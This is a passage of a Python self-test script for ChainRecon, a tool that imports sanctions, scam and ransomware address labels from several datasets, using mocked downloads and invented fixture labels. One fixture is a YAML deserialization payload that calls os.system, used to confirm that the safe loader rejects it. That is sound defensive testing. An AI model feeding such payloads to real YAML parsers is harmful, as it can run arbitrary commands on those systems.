    labels._KNOWN.clear()
    chain39 = {a: (labels.lookup(a) or {}).get("chain") for a in
               (BTC39, ETH39, TRX39, USDT_E39, USDT_T39, USDT_O39, LTC39, SOL39)}
    check("every ticker is read: BTC, ETH, TRX, USDT, LTC and SOL addresses are stored",
          ofac39[0] == 9 and ofac39[1] is None, str(ofac39))
    check("an address filed under the wrong ticker is kept with the chain it validates for",
          (labels.lookup(MIS39) or {}).get("chain") == "tron"
          and "kept 1 listed under another ticker's name" in ofac39[2], ofac39[2])
    check("each address gets the chain it validates for; USDT mixes 0x, T… and Omni (BTC)",
          chain39 == {BTC39: "btc", ETH39: "eth", TRX39: "tron", USDT_E39: "eth", USDT_T39: "tron",
                      USDT_O39: "btc", LTC39: "ltc", SOL39: "sol"}, str(chain39))
    check("XMR addresses are counted and skipped, not stored",
          "skipped 2 on chains ChainRecon does not trace (XMR 2)" in ofac39[2]
          and all(labels.lookup(a) is None for a in XMR39), ofac39[2])
    check("an address with a broken checksum is counted and skipped",
          "skipped 1 that are not valid addresses" in ofac39[2] and labels.lookup(BADBTC39) is None, ofac39[2])
    check("a skipped ticker that cannot be fetched is only mentioned", "could not count ZEC" in ofac39[2],
          ofac39[2])
    check("a Tron and a Bitcoin address on the list are sanctioned, with OFAC as source",
          labels.type_of(TRX39) == "sanctioned" and labels.type_of(BTC39) == "sanctioned"
          and labels.lookup(TRX39)["dataset"] == "ofac-0xb10c"
          and labels.lookup(TRX39)["upstream"] == "US Treasury OFAC SDN list")
    run39 = CliRunner().invoke(cli39.app, ["update-labels"])
    check("update-labels prints the count and what was skipped",
          "9 addresses" in run39.output and "XMR 2" in run39.output, run39.output)
    out39 = CliRunner().invoke(cli39.app, ["label", USDT_T39]).output
    check("`chainrecon label` answers for a sanctioned Tron USDT address",
          "OFAC SDN (sanctioned)" in out39 and "risk 100/100" in out39, out39)
    # TRX cannot be fetched: the whole list keeps its previous copy, ETH included
    answers39[labels.ofac_url("TRX")] = labels.requests.ConnectionError("down")
    answers39[labels.ofac_url("ETH")] = ""
    res39b = {n: (c, e) for n, c, e, _ in labels.update()}
    labels._KNOWN.clear()
    check("a traced ticker that cannot be fetched keeps the previous copy of every ticker",
          "TRX" in (res39b[labels.SOURCES[1]["name"]][1] or "")
          and labels.type_of(ETH39) == "sanctioned" and labels.type_of(TRX39) == "sanctioned",
          str(res39b))
    # an older version's entry under the old OFAC list name joins the OFAC dataset
    labels._IMPORTED.write_text(json.dumps({"0x" + "e1" * 20: {
        "name": "OFAC SDN (sanctioned)", "type": "sanctioned",
        "source": "OFAC, downloaded 2026-01-03", "list": "OFAC SDN — sanctioned ETH addresses"}}))
    bulk31.DB_PATH = dir39 / "fresh.sqlite"
    bulk31._reset()
    labels.migrate()
    check("an old file's entry under the former OFAC list name is migrated into ofac-0xb10c",
          (bulk31.lookup_imported("0x" + "e1" * 20) or {}).get("dataset") == "ofac-0xb10c")
finally:
    labels.requests.get, labels._IMPORTED, bulk31.DB_PATH = real_get39, real_imported39, real_db39
    bulk31._reset()
    labels._KNOWN.clear()

# ---------------------------------------------------------------- GraphSense TagPacks
section("40. GraphSense TagPacks: per-tag provenance, confidence → strength, PyYAML optional")
import io
import zipfile as zip40
dir40 = Path(tempfile.mkdtemp())
real_get40, real_imported40, real_db40 = labels.requests.get, labels._IMPORTED, bulk31.DB_PATH
labels._IMPORTED = dir40 / "imported_labels.json"
bulk31.DB_PATH = dir40 / "bulk_labels.sqlite"
bulk31._reset()
TP40 = next(s for s in labels.SOURCES if s["format"] == "tagpacks")
# real addresses (valid checksums); what the fixture packs say about them is invented
ARCH40, BMEX40 = "1Archive1n2C579dMsAu3iC6tWzuQJz8dN", "3BMEXbSSrK2K7cRgqxrtqUWfxowBBrW1BE"
CJ40, PH40, WEAK40, NOCONF40 = ("bc1qnfu52l5vgg0gf2hw98epfvupveepnq7tg5l75h", "0x" + "4c" * 20,
                                "0x" + "5d" * 20, "0x" + "6e" * 20)
HEUR40, FROZEN40, SANC40 = "0x" + "7f" * 20, "0x" + "8a" * 20, "TA3rH2A7iHnm6pKH8gr9cK1EZnShnmZdFg"
XMR40 = "44dZUJ7w1T3fKAvFW8XyXUVoAGSbFvXef2wcbnsjNKGWYorpLJBjth5VKSFhLGkpYKJb2J341tdZHBnbpv72WL7e8zuxfR2"
PACKS40 = {
    # header-level fields, inherited by every tag; one tag overrides some of them
    "header.yaml": f"""title: Fixture reserve wallets
creator: selftest
confidence: service_data
category: exchange
currency: BTC
label: fixture exchange reserve
source: https://example.org/por
lastmod: 2022-11-16
actor: fixturex
is_cluster_definer: true
tags:
- address: {BMEX40}
- address: {ARCH40}
  label: Internet Archive
  category: organization
  confidence: ownership
  source: https://archive.org/donate/cryptocurrency/
  lastmod: 2024-01-02
""",
    # tag-level fields only
    "tags/tag-level.yaml": f"""title: Fixture tag-level pack
creator: selftest
tags:
- address: '{PH40}'
  currency: ETH
  label: fake-wallet.example
  source: https://example.org/scamdb
  abuse: phishing
  confidence: forensic
- address: '{WEAK40}'
  currency: ETH
  label: weak crawl
  source: https://example.org/crawl
  abuse: scam
  confidence: web_crawl
- address: '{HEUR40}'
  currency: ETH
  label: heuristic guess
  source: https://example.org/guess
  category: exchange
  confidence: heuristic
- address: '{NOCONF40}'
  currency: ETH
  label: no confidence given
  source: https://example.org/none
  abuse: phishing
- address: {CJ40}
  currency: BTC
  label: Samourai Wallet
  source: https://example.org/coinjoins
  category: coinjoin
  confidence: forensic
- address: '{FROZEN40}'
  currency: ETH
  label: USDT_blacklisted
  source: https://example.org/frozen
  category: black_list
  confidence: ledger_immanent
- address: {XMR40}
  currency: XMR
  label: monero
  source: https://example.org/xmr
  confidence: authority_data
- address: '0xnot-an-address'
  currency: ETH
  label: broken
  source: https://example.org/broken
  confidence: forensic
""",
    # aidecisions_ofac-style: the SDN entity's name, no address of its own type
    "aidecisions_ofac.yaml": f"""title: OFAC SDN crypto addresses (fixture)
creator: selftest
confidence: authority_data
lastmod: '2026-09-14'
tags:
- address: {SANC40}
  currency: TRX
  label: FIXTURE SANCTIONED ENTITY
  source: https://www.treasury.gov/ofac/downloads/sdn.csv
  category: sanction
""",
    "broken.yaml": "title: [unclosed\ntags: {",
}
EVIL40 = "title: !!python/object/apply:os.system ['echo pwned']\ntags: []\n"


def zip40_of(packs):
    buf = io.BytesIO()
    with zip40.ZipFile(buf, "w") as z:
        z.writestr("graphsense-tagpacks-master/README.md", "readme")
        z.writestr("graphsense-tagpacks-master/actors/graphsense.actorpack.yaml", "actors: []")
        for n, text in packs.items():
            z.writestr(f"graphsense-tagpacks-master/packs/{n}", text)
    return buf.getvalue()


class Resp40:
    def __init__(self, body):
        self.content = body if isinstance(body, bytes) else body.encode()
        self.text = self.content.decode("utf-8", "replace")
    def raise_for_status(self): pass
    def json(self): return json.loads(self.text)


answers40 = {labels.ofac_url(t): "" for t in labels.OFAC_TICKERS}
answers40.update({labels.SOURCES[0]["url"]: "[]", labels.ofac_url("TRX"): f"{SANC40}\n",
                  TP40["url"]: zip40_of(PACKS40),
                  EL_URL: labels.requests.ConnectionError("not in this section"),
                  WA_URL: labels.requests.ConnectionError("not in this section"),
                  RW_URL: labels.requests.ConnectionError("not in this section"), POOLS_URL: labels.requests.ConnectionError("not in this section")})
asked40 = []


def get40(url, timeout=30):
    asked40.append(url)
    a = answers40[url]
    if isinstance(a, Exception):
        raise a
    return Resp40(a)


labels.requests.get = get40
try:
    if labels._yaml() is None:
        check("PyYAML is installed for the TagPack checks (pip install -e \".[labels]\")", False)
    else:
        res40 = {n: (c, e, note) for n, c, e, note in labels.update()}
        gs40 = res40[TP40["name"]]
        labels._KNOWN.clear()
        rows40 = {r["key"]: r for a in (BMEX40, ARCH40, PH40, WEAK40, HEUR40, NOCONF40, CJ40, SANC40)
                  for r in bulk31.imported_rows(a) if r["dataset"] == "graphsense-tagpacks"}
        check("the TagPacks are read from the archive and stored as one dataset",
              gs40[1] is None and gs40[0] == 8 and "4 packs" in gs40[2], str(gs40))
        bm40 = rows40.get(BMEX40.lower(), {})
        check("a tag inherits the pack header: label, category, source, confidence, actor, lastmod",
              (bm40.get("name"), bm40.get("type"), bm40.get("category"), bm40.get("upstream"),
               bm40.get("confidence"), bm40.get("strength"), bm40.get("kind"), bm40.get("actor"),
               bm40.get("lastmod"), bm40.get("chain"), bm40.get("licence"))
              == ("fixture exchange reserve", "exchange", "exchange", "https://example.org/por",
                  "service_data", 2, "attribution", "fixturex", "2022-11-16", "btc", "MIT"), str(bm40))
        ar40 = rows40.get(ARCH40.lower(), {})
        check("a tag's own fields override the header's",
              (ar40.get("name"), ar40.get("type"), ar40.get("confidence"), ar40.get("strength"),
               ar40.get("upstream"), ar40.get("lastmod"))
              == ("Internet Archive", "service", "ownership", 3,
                  "https://archive.org/donate/cryptocurrency/", "2024-01-02"), str(ar40))
        check("abuse maps to a type; forensic → strength 2, web_crawl → strength 1",
              labels.type_of(PH40) == "scam" and labels.lookup(PH40)["strength"] == 2
              and labels.lookup(PH40)["upstream"] == "https://example.org/scamdb"
              and labels.lookup(WEAK40)["strength"] == 1 and labels.lookup(WEAK40)["confidence"] == "web_crawl")
        check("a `heuristic` tag is stored as heuristic and never shown as the label",
              rows40[HEUR40]["kind"] == "heuristic" and rows40[HEUR40]["strength"] == 0
              and labels.lookup(HEUR40) is None and labels.type_of(HEUR40) == "unknown")
        check("a tag with no confidence counts as unknown: heuristic, not shown",
              rows40[NOCONF40]["kind"] == "heuristic" and labels.lookup(NOCONF40) is None)
        check("a CoinJoin participant is heuristic whatever its confidence, never a mixer label",
              rows40[CJ40.lower()]["kind"] == "heuristic" and labels.type_of(CJ40) == "unknown")
        check("a stablecoin-blacklist tag, an XMR tag and an invalid address are counted and skipped",
              not bulk31.imported_rows(FROZEN40) and not bulk31.imported_rows(XMR40)
              and "skipped 1 stablecoin-blacklist tags (historical, unfreezes not applied; "
                  "current blacklists come from wallet-attribution)" in gs40[2]
              and bulk31.freezes(FROZEN40) == []
              and "(XMR 1)" in gs40[2] and "skipped 1 that are not valid addresses" in gs40[2], gs40[2])
        check("a pack that is not valid YAML is named, the rest are imported",
              "could not read 1 packs (broken.yaml)" in gs40[2], gs40[2])
        evil40 = labels._tagpack_rows({"evil.yaml": EVIL40}, TP40, "2026-11-16", labels._yaml())
        check("only the safe loader is used: a !!python/object pack is unreadable, not executed",
              evil40 == ([], "could not read 1 packs (evil.yaml)"), str(evil40))
        sanc40 = labels.lookup(SANC40)
        check("an OFAC-listed address gets the SDN entity name from the aidecisions_ofac pack",
              sanc40["type"] == "sanctioned" and sanc40["dataset"] == "ofac-0xb10c"
              and sanc40["name"] == "OFAC SDN (sanctioned): FIXTURE SANCTIONED ENTITY"
              and "entity name from graphsense-tagpacks" in sanc40["source"], str(sanc40))
        check("a sanctions tag alone never makes an address sanctioned",
              rows40[SANC40.lower()]["type"] == "unknown" and rows40[SANC40.lower()]["category"] == "sanction")
        run40 = " ".join(CliRunner().invoke(cli39.app, ["update-labels"]).output.split())
        check("update-labels prints the TagPack count and what was skipped",
              "GraphSense" in run40 and "8 addresses" in run40
              and "3 stored as heuristic" in run40, run40)
        out40 = CliRunner().invoke(cli39.app, ["label", PH40]).output
        check("`chainrecon label` answers for a GraphSense address", "fake-wallet.example" in out40, out40)
        # a failed download keeps the previous copy
        answers40[TP40["url"]] = labels.requests.ConnectionError("down")
        err40 = {n: e for n, _, e, _ in labels.update()}[TP40["name"]]
        labels._KNOWN.clear()
        check("a failed TagPack download keeps the previous copy",
              "kept the previous copy" in (err40 or "") and labels.type_of(PH40) == "scam", str(err40))
        # without PyYAML: nothing is downloaded, the user is told how to enable it
        answers40[TP40["url"]] = zip40_of({})
        saved_yaml40 = sys.modules.get("yaml")
        sys.modules["yaml"] = None
        try:
            asked40.clear()
            noyaml40 = {n: (c, e) for n, c, e, _ in labels.update()}[TP40["name"]]
            run40b = CliRunner().invoke(cli39.app, ["update-labels"])
        finally:
            if saved_yaml40 is not None:
                sys.modules["yaml"] = saved_yaml40
            else:
                sys.modules.pop("yaml", None)
        labels._KNOWN.clear()
        check("without PyYAML, GraphSense is skipped with how to enable it, and not downloaded",
              noyaml40[0] == 0 and "PyYAML is not installed" in (noyaml40[1] or "")
              and ".[labels]" in noyaml40[1] and TP40["url"] not in asked40, str(noyaml40))
        check("without PyYAML, the other lists still update and the previous TagPacks stay",
              labels.type_of(SANC40) == "sanctioned" and labels.type_of(PH40) == "scam"
              and "PyYAML" in run40b.output, run40b.output)
finally:
    labels.requests.get, labels._IMPORTED, bulk31.DB_PATH = real_get40, real_imported40, real_db40
    bulk31._reset()
    labels._KNOWN.clear()

# ---------------------------------------------------------------- eth-labels
section("41. eth-labels: EVM account labels from Etherscan-family label clouds, weak")
dir41 = Path(tempfile.mkdtemp())
real_get41, real_imported41, real_db41 = labels.requests.get, labels._IMPORTED, bulk31.DB_PATH
labels._IMPORTED = dir41 / "imported_labels.json"
bulk31.DB_PATH = dir41 / "bulk_labels.sqlite"
bulk31._reset()
EL41 = next(s for s in labels.SOURCES if s["format"] == "eth-labels-csv")
# what the fixture says about these addresses is invented
PH41, MULTI41, CB41, AVAX41, TC41, BYB41, SS41 = ("0x" + h * 20 for h in
                                                  ("a1", "b2", "c3", "d4", "e5", "f6", "17"))
CSV41 = f"""address,chainId,label,nameTag
"{PH41}",1,"phish-hack","Fake_Phishing1"
"{MULTI41}",1,"token-contract","Fixture Token"
"{MULTI41}",56,"phish-hack","Fake_Phishing9"
"{CB41}",8453,"exchange","null"
"{CB41}",8453,"coinbase","Coinbase 1"
"{AVAX41}",43114,"exchange","Avalanche Exchange"
"0x1985EA6E...2Fdb25c87",1,"phish-hack","Truncated"
"{TC41}",1,"ofac-sanctions-lists","Tornado.Cash: 100 ETH"
"{TC41}",1,"tornado-cash","Tornado.Cash: 100 ETH"
"{BYB41}",1,"bybit-exploit","Bybit Exploiter 7"
"{SS41}",1,"exchange","Fixture Exchange 2"
"""
answers41 = {labels.ofac_url(t): "" for t in labels.OFAC_TICKERS}
answers41.update({labels.SOURCES[0]["url"]: f'["{SS41}"]',
                  TP_URL: labels.requests.ConnectionError("not in this section"),
                  WA_URL: labels.requests.ConnectionError("not in this section"),
                  RW_URL: labels.requests.ConnectionError("not in this section"), POOLS_URL: labels.requests.ConnectionError("not in this section"),
                  EL41["url"]: CSV41})
answers41.setdefault(POOLS_URL, labels.requests.ConnectionError("not in this section"))
labels.requests.get = lambda url, timeout=30: (
    (_ for _ in ()).throw(answers41[url]) if isinstance(answers41.get(url), Exception) else Resp31(answers41[url]))
try:
    res41 = {n: (c, e, note) for n, c, e, note in labels.update(etherscan_derived=True)}[EL41["name"]]
    labels._KNOWN.clear()
    check("eth-labels is stored as its own dataset; untraced chains and invalid rows are counted",
          res41[1] is None and res41[0] == 6 and "(avalanche 1)" in res41[2]
          and "skipped 1 that are not valid addresses" in res41[2], str(res41))
    ph41 = labels.lookup(PH41) or {}
    check("a row keeps chainId → chain, strength 1, upstream naming the explorer's label cloud",
          (ph41.get("name"), ph41.get("type"), ph41.get("chain"), ph41.get("dataset"),
           ph41.get("strength"), ph41.get("kind"), ph41.get("upstream"), ph41.get("category"))
          == ("Fake_Phishing1", "scam", "eth", "eth-labels", 1, "attribution",
              "Etherscan-family label cloud (etherscan.io)", "phish-hack"), str(ph41))
    multi41 = labels.lookup(MULTI41) or {}
    check("an address on two chains keeps the riskier chain's tag and that chain's slugs",
          (multi41.get("chain"), multi41.get("type"), multi41.get("name"), multi41.get("category"))
          == ("bsc", "scam", "Fake_Phishing9", "phish-hack"), str(multi41))
    cb41 = labels.lookup(CB41) or {}
    check("a 'null' name tag falls back to another tag of the address",
          (cb41.get("chain"), cb41.get("type"), cb41.get("name"))
          == ("base", "exchange", "Coinbase 1"), str(cb41))
    check("an address only on a chain ChainRecon does not trace is not stored",
          not bulk31.imported_rows(AVAX41))
    check("an OFAC slug never makes an address sanctioned; Tornado Cash stays mixer",
          labels.type_of(TC41) == "mixer" and "ofac-sanctions-lists" in labels.lookup(TC41)["category"])
    check("an '<name>-exploit' slug is a scam label", labels.type_of(BYB41) == "scam")
    check("a stronger source wins over eth-labels: ScamSniffer's phishing label is shown",
          labels.lookup(SS41)["dataset"] == "scamsniffer"
          and {r["dataset"] for r in bulk31.imported_rows(SS41)} == {"scamsniffer", "eth-labels"})
    from chainrecon.labels import audit as audit41
    ev41 = audit41.evidence(PH41)
    check("`labels why` reports the eth-labels label as strength 1",
          ev41["known"] and ev41["strength"] == 1 and "eth-labels" in ev41["source"], str(ev41))
    run41 = " ".join(CliRunner().invoke(cli39.app, ["update-labels", "--etherscan-derived"]).output.split())
    check("update-labels prints the eth-labels count and what was skipped",
          "eth-labels" in run41 and "6 addresses" in run41 and "avalanche 1" in run41, run41)
    # a broken file or a failed download keeps the previous copy
    answers41[EL41["url"]] = "addr,chain\n0x00,1\n"
    bad41 = {n: e for n, _, e, _ in labels.update(etherscan_derived=True)}[EL41["name"]]
    answers41[EL41["url"]] = labels.requests.ConnectionError("down")
    down41 = {n: e for n, _, e, _ in labels.update(etherscan_derived=True)}[EL41["name"]]
    labels._KNOWN.clear()
    check("a file with other columns or a failed download keeps the previous copy",
          "unexpected columns" in (bad41 or "") and "kept the previous copy" in (down41 or "")
          and labels.type_of(PH41) == "scam", f"{bad41} | {down41}")
finally:
    labels.requests.get, labels._IMPORTED, bulk31.DB_PATH = real_get41, real_imported41, real_db41
    bulk31._reset()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- wallet-attribution
section("42. wallet-attribution: only rows from upstreams not imported directly")
import gzip as gzip42
dir42 = Path(tempfile.mkdtemp())
real_get42, real_imported42, real_db42 = labels.requests.get, labels._IMPORTED, bulk31.DB_PATH
labels._IMPORTED = dir42 / "imported_labels.json"
bulk31.DB_PATH = dir42 / "bulk_labels.sqlite"
bulk31._reset()
WA42 = next(s for s in labels.SOURCES if s["format"] == "wallet-attribution-csv")
# what the fixture says about these addresses is invented
GS42, MERGED42, HACK42, FROZEN42, AVAX42, SANC42, MULTI42 = ("0x" + h * 20 for h in
                                                             ("a2", "b3", "c4", "d5", "e6", "f7", "18"))
CEX42, RANSOM42 = "1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa", "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq"
DL42 = "https://github.com/DefiLlama/DefiLlama-Adapters"
CSV42 = f"""address,network,entity,label,category,source,source_url,confidence,last_updated
{GS42},ethereum,Fixture,Fixture Exchange 1,exchange,graphsense,https://github.com/graphsense/graphsense-tagpacks,high,2026-10-01
{MERGED42},ethereum,Fixture,Fixture Exchange 2,exchange,graphsense+defillama-cex,https://github.com/graphsense/graphsense-tagpacks,high,2026-10-01
{CEX42},bitcoin,FixtureCEX,FixtureCEX (proof-of-reserves),exchange,defillama-cex,{DL42},high,2026-10-01
{HACK42},ethereum,Fixture Exploiter,Fixture Exploiter 1,hack,etherscan-labels,https://github.com/brianleect/etherscan-labels,medium,2026-10-01
{FROZEN42},tron,,Blacklisted by Tether,frozen,tether-blacklist,https://tronscan.org/,high,2026-10-01
{AVAX42},avalanche,Fixture,Fixture Avalanche,exchange,defillama-cex,{DL42},high,2026-10-01
0x1985EA6E...2Fdb25c87,ethereum,Fixture,Truncated,scam,etherscan-labels,https://github.com/brianleect/etherscan-labels,medium,2026-10-01
{SANC42},ethereum,OFAC SDN,OFAC Blocked: Fixture,sanctioned,etherscan-labels,https://github.com/brianleect/etherscan-labels,medium,2026-10-01
{MULTI42},ethereum,Fixture,Fixture Exchange 3,exchange,defillama-cex,{DL42},high,2026-10-01
{MULTI42},polygon,Fixture,Fake_Phishing42,scam,etherscan-labels,https://github.com/brianleect/etherscan-labels,medium,2026-10-01
{RANSOM42},bitcoin,,Ransomware: Fixture,ransomware,ransomwhere,https://ransomwhe.re,high,2026-10-01
"""
answers42 = {labels.ofac_url(t): "" for t in labels.OFAC_TICKERS}
answers42.update({labels.SOURCES[0]["url"]: "[]",
                  TP_URL: labels.requests.ConnectionError("not in this section"),
                  EL_URL: labels.requests.ConnectionError("not in this section"),
                  RW_URL: labels.requests.ConnectionError("not in this section"), POOLS_URL: labels.requests.ConnectionError("not in this section"),
                  WA42["url"]: gzip42.compress(CSV42.encode())})
answers42.setdefault(POOLS_URL, labels.requests.ConnectionError("not in this section"))
labels.requests.get = lambda url, timeout=30: (
    (_ for _ in ()).throw(answers42[url]) if isinstance(answers42.get(url), Exception) else Resp40(answers42[url]))
try:
    res42 = {n: (c, e, note) for n, c, e, note in labels.update(etherscan_derived=True)}[WA42["name"]]
    labels._KNOWN.clear()
    check("wallet-attribution is stored as its own dataset; what was skipped is counted",
          res42[1] is None and res42[0] == 4
          and "skipped 3 rows citing a source imported directly (graphsense 2, ransomwhere 1)"
          in res42[2]
          and "kept 0 Tether and 0 Circle blacklist entries as facts (not labels)" in res42[2]
          and "skipped 1 blacklist entries: 1 not valid addresses" in res42[2]
          and "(avalanche 1)" in res42[2]
          and "skipped 1 that are not valid addresses" in res42[2], str(res42))
    check("a graphsense row and a row merged with graphsense are skipped (one piece of evidence)",
          not bulk31.imported_rows(GS42) and not bulk31.imported_rows(MERGED42))
    cex42 = labels.lookup(CEX42) or {}
    check("a defillama-cex row is kept with source/source_url as upstream, confidence high → strength 2",
          (cex42.get("name"), cex42.get("type"), cex42.get("chain"), cex42.get("dataset"),
           cex42.get("strength"), cex42.get("kind"), cex42.get("upstream"), cex42.get("confidence"))
          == ("FixtureCEX (proof-of-reserves)", "exchange", "btc", "wallet-attribution", 2,
              "attribution", f"defillama-cex ({DL42})", "high"), str(cex42))
    hack42 = labels.lookup(HACK42) or {}
    check("a medium etherscan-labels 'hack' row is a weak scam label",
          (hack42.get("type"), hack42.get("strength"), hack42.get("category"))
          == ("scam", 1, "hack"), str(hack42))
    check("a stablecoin freeze is not stored as a label (decision 10)",
          not bulk31.imported_rows(FROZEN42))
    check("a 'sanctioned' category never makes an address sanctioned (decision 12)",
          labels.type_of(SANC42) == "unknown" and labels.lookup(SANC42)["category"] == "sanctioned")
    multi42 = labels.lookup(MULTI42) or {}
    check("an address on two networks keeps the riskier row",
          (multi42.get("chain"), multi42.get("type"), multi42.get("name"))
          == ("polygon", "scam", "Fake_Phishing42"), str(multi42))
    check("Ransomwhere rows are skipped: Ransomwhere is imported directly (task 2.7)",
          not bulk31.imported_rows(RANSOM42))
    from chainrecon.labels import audit as audit42
    ev42 = audit42.evidence(CEX42)
    check("`labels why` names wallet-attribution and the upstream it cites",
          ev42["known"] and "wallet-attribution" in ev42["source"] and "defillama-cex" in ev42["source"],
          str(ev42))
    run42 = " ".join(CliRunner().invoke(cli39.app, ["update-labels", "--etherscan-derived"]).output.split())
    check("update-labels prints the wallet-attribution count and what was skipped",
          "wallet-attribution" in run42 and "4 addresses" in run42 and "graphsense 2" in run42, run42)
    # a file with other columns, a corrupt archive or a failed download keeps the previous copy
    answers42[WA42["url"]] = gzip42.compress(b"addr,chain\n0x00,1\n")
    bad42 = {n: e for n, _, e, _ in labels.update(etherscan_derived=True)}[WA42["name"]]
    answers42[WA42["url"]] = b"\x1f\x8b\x08\x00broken"
    broken42 = {n: e for n, _, e, _ in labels.update(etherscan_derived=True)}[WA42["name"]]
    answers42[WA42["url"]] = labels.requests.ConnectionError("down")
    down42 = {n: e for n, _, e, _ in labels.update(etherscan_derived=True)}[WA42["name"]]
    labels._KNOWN.clear()
    check("other columns, a corrupt archive or a failed download keep the previous copy",
          "unexpected columns" in (bad42 or "") and "kept the previous copy" in (broken42 or "")
          and "kept the previous copy" in (down42 or "") and labels.type_of(CEX42) == "exchange",
          f"{bad42} | {broken42} | {down42}")
finally:
    labels.requests.get, labels._IMPORTED, bulk31.DB_PATH = real_get42, real_imported42, real_db42
    bulk31._reset()
    labels._KNOWN.clear()


section("43. Ransomwhere: crowdsourced ransomware payment addresses, family kept, weak")
dir43 = Path(tempfile.mkdtemp())
real_get43, real_imported43, real_db43 = labels.requests.get, labels._IMPORTED, bulk31.DB_PATH
labels._IMPORTED = dir43 / "imported_labels.json"
bulk31.DB_PATH = dir43 / "bulk_labels.sqlite"
bulk31._reset()
RW43 = next(s for s in labels.SOURCES if s["format"] == "ransomwhere-json")
# real Bitcoin address shapes; what the fixture says about them is invented
LOCKY43, UNL43, BOTH43, SEG43 = ("1A1zP1eP5QGefi2DMPTfTL5SLmv7DivfNa", "3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy",
                                 "1BvBMSEYstWetqTFn5Au4m4GFg7xJaNVN2",
                                 "bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq")
TX43 = [{"hash": "ab" * 32, "time": 1587839053, "amount": 43577930, "amountUSD": 3298.8}]
JSON43 = json.dumps([
    {"address": LOCKY43, "blockchain": "bitcoin", "family": "Locky", "transactions": TX43,
     "createdAt": "2021-07-08T06:43:08.978Z", "updatedAt": "2021-09-22T20:53:57.424Z"},
    {"address": UNL43, "blockchain": "bitcoin", "family": "Unlabeled", "transactions": [],
     "updatedAt": "2024-10-27T19:06:11.403Z"},
    {"address": BOTH43, "blockchain": "bitcoin", "family": "Unlabeled", "updatedAt": "2022-01-01T00:00:00Z"},
    {"address": BOTH43, "blockchain": "bitcoin", "family": "Conti", "updatedAt": "2023-05-05T00:00:00Z"},
    {"address": SEG43, "blockchain": "bitcoin", "family": "Fixture <b>Locker</b>"},
    {"address": "0x" + "43" * 20, "blockchain": "ethereum", "family": "Fixture"},
    {"address": "1notabitcoinaddress", "blockchain": "bitcoin", "family": "Locky"},
])
answers43 = {labels.ofac_url(t): "" for t in labels.OFAC_TICKERS}
answers43.update({labels.SOURCES[0]["url"]: "[]",
                  TP_URL: labels.requests.ConnectionError("not in this section"),
                  EL_URL: labels.requests.ConnectionError("not in this section"),
                  WA_URL: labels.requests.ConnectionError("not in this section"),
                  RW43["url"]: JSON43})
answers43.setdefault(POOLS_URL, labels.requests.ConnectionError("not in this section"))
labels.requests.get = lambda url, timeout=30: (
    (_ for _ in ()).throw(answers43[url]) if isinstance(answers43.get(url), Exception) else Resp40(answers43[url]))
try:
    res43 = {n: (c, e, note) for n, c, e, note in labels.update()}[RW43["name"]]
    labels._KNOWN.clear()
    check("Ransomwhere is stored as its own dataset; what was skipped is counted",
          res43[1] is None and res43[0] == 4 and "1 with family Unlabeled" in res43[2]
          and "skipped 1 on chains ChainRecon does not trace (ethereum 1)" in res43[2]
          and "skipped 1 that are not valid addresses" in res43[2], str(res43))
    lk43 = labels.lookup(LOCKY43) or {}
    lkrow43 = next(iter(bulk31.imported_rows(LOCKY43)), {})
    check("the family is the category; type scam, strength 1, CC BY 4.0, lastmod from updatedAt",
          (lk43.get("name"), lk43.get("type"), lk43.get("category"), lk43.get("chain"),
           lk43.get("dataset"), lk43.get("strength"), lk43.get("kind"), lk43.get("licence"),
           lkrow43.get("lastmod"), lk43.get("upstream"))
          == ("Ransomware: Locky", "scam", "ransomware: Locky", "btc", "ransomwhere", 1,
              "attribution", "CC BY 4.0", "2021-09-22", "ransomwhe.re crowdsourced reports"),
          str(lk43))
    check("an Unlabeled family stays Unlabeled, not guessed",
          (labels.lookup(UNL43) or {}).get("category") == "ransomware: Unlabeled"
          and labels.type_of(UNL43) == "scam")
    both43 = next(iter(bulk31.imported_rows(BOTH43)), {})
    check("an address reported twice keeps the named family and the latest date",
          (both43.get("category"), both43.get("lastmod")) == ("ransomware: Conti", "2023-05-05"),
          str(both43))
    check("a family name is stored as given (escaped where it is shown)",
          labels.label_of(SEG43) == "Ransomware: Fixture <b>Locker</b>")
    check("transactions and amounts are not stored", "transactions" not in json.dumps(lk43)
          and "43577930" not in json.dumps(bulk31.imported_rows(LOCKY43)))
    from chainrecon.labels import audit as audit43
    ev43 = audit43.evidence(LOCKY43)
    check("`labels why` names Ransomwhere as a weak source",
          ev43["known"] and ev43["strength"] == 1 and "Ransomwhere" in ev43["source"], str(ev43))
    run43 = " ".join(CliRunner().invoke(cli39.app, ["update-labels"]).output.split())
    check("update-labels prints the Ransomwhere count and the Unlabeled count",
          "Ransomwhere" in run43 and "4 addresses" in run43 and "1 with family Unlabeled" in run43,
          run43)
    # the API export wraps the list in {"result": …}; it is read the same way
    answers43[RW43["url"]] = json.dumps({"result": json.loads(JSON43)[:1]})
    wrapped43 = {n: c for n, c, _, _ in labels.update()}[RW43["name"]]
    check("the api.ransomwhe.re/export shape is read too", wrapped43 == 1, str(wrapped43))
    # a JSON object of another shape, broken JSON or a failed download keeps the previous copy
    answers43[RW43["url"]] = json.dumps(json.loads(JSON43))
    labels.update()
    answers43[RW43["url"]] = json.dumps({"addresses": []})
    bad43 = {n: e for n, _, e, _ in labels.update()}[RW43["name"]]
    answers43[RW43["url"]] = "[{\"address\": "
    broken43 = {n: e for n, _, e, _ in labels.update()}[RW43["name"]]
    answers43[RW43["url"]] = labels.requests.ConnectionError("down")
    down43 = {n: e for n, _, e, _ in labels.update()}[RW43["name"]]
    labels._KNOWN.clear()
    check("another shape, broken JSON or a failed download keep the previous copy",
          "expected a JSON list" in (bad43 or "") and "kept the previous copy" in (broken43 or "")
          and "kept the previous copy" in (down43 or "") and labels.type_of(UNL43) == "scam",
          f"{bad43} | {broken43} | {down43}")
finally:
    labels.requests.get, labels._IMPORTED, bulk31.DB_PATH = real_get43, real_imported43, real_db43
    bulk31._reset()
    labels._KNOWN.clear()


# ---------------------------------------------------------------- sanctions: current list only
section("44. sanctions only from the current official list; old tags are a note")
import sqlite3 as sqlite44
dir44 = Path(tempfile.mkdtemp())
real_get44, real_imported44, real_db44 = labels.requests.get, labels._IMPORTED, bulk31.DB_PATH
labels._IMPORTED = dir44 / "imported_labels.json"
